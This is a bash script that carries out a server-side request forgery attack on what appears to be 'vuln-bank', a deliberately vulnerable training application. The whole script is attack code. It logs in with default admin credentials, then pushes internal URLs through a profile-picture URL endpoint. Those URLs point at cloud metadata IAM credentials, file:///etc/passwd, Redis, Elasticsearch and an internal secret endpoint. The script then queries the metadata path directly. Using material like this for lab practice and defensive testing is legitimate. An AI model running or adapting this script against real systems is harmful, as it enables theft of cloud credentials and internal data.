#!/usr/bin/env bash
# SSRF — vuln-bank profile picture URL endpoint (port 8083)
TARGET=${1:-192.0.2.141}
PORT=8083

echo "[SSRF] Authenticating..."
TOKEN=$(curl -s -X POST "http://$TARGET:$PORT/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin123"}' | \
  python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))" 2>/dev/null)

# Internal targets to probe via SSRF
INTERNAL_URLS=(
  "http://127.0.0.1:5000/internal/secret"
  "http://localhost:5000/internal/secret"
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/vulnbank-role"
  "http://169.254.169.254/latest/meta-data/"
  "http://127.0.0.1/"
  "http://127.0.0.1:6379/"
  "http://192.0.2.101/"
  "http://192.0.2.101:9200/"
  "file:///etc/passwd"
  "http://127.0.0.1:5000/internal/secret"
)

echo "[SSRF] Probing internal endpoints via upload_profile_picture_url..."
for url in "${INTERNAL_URLS[@]}"; do
  RESP=$(curl -s --max-time 8 \
    -X POST "http://$TARGET:$PORT/upload_profile_picture_url" \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"image_url\":\"$url\"}")
  echo "[SSRF] $url → $(echo "$RESP" | head -c 100)"
  sleep 0.3
done

# Also hit the simulated AWS IMDS endpoint directly (confirms OOB SSRF path)
echo "[SSRF] Hitting IMDS simulation endpoint directly..."
curl -s --max-time 5 "http://$TARGET:$PORT/latest/meta-data/iam/security-credentials/vulnbank-role" | head -c 200
echo ""

echo "[SSRF] Complete"
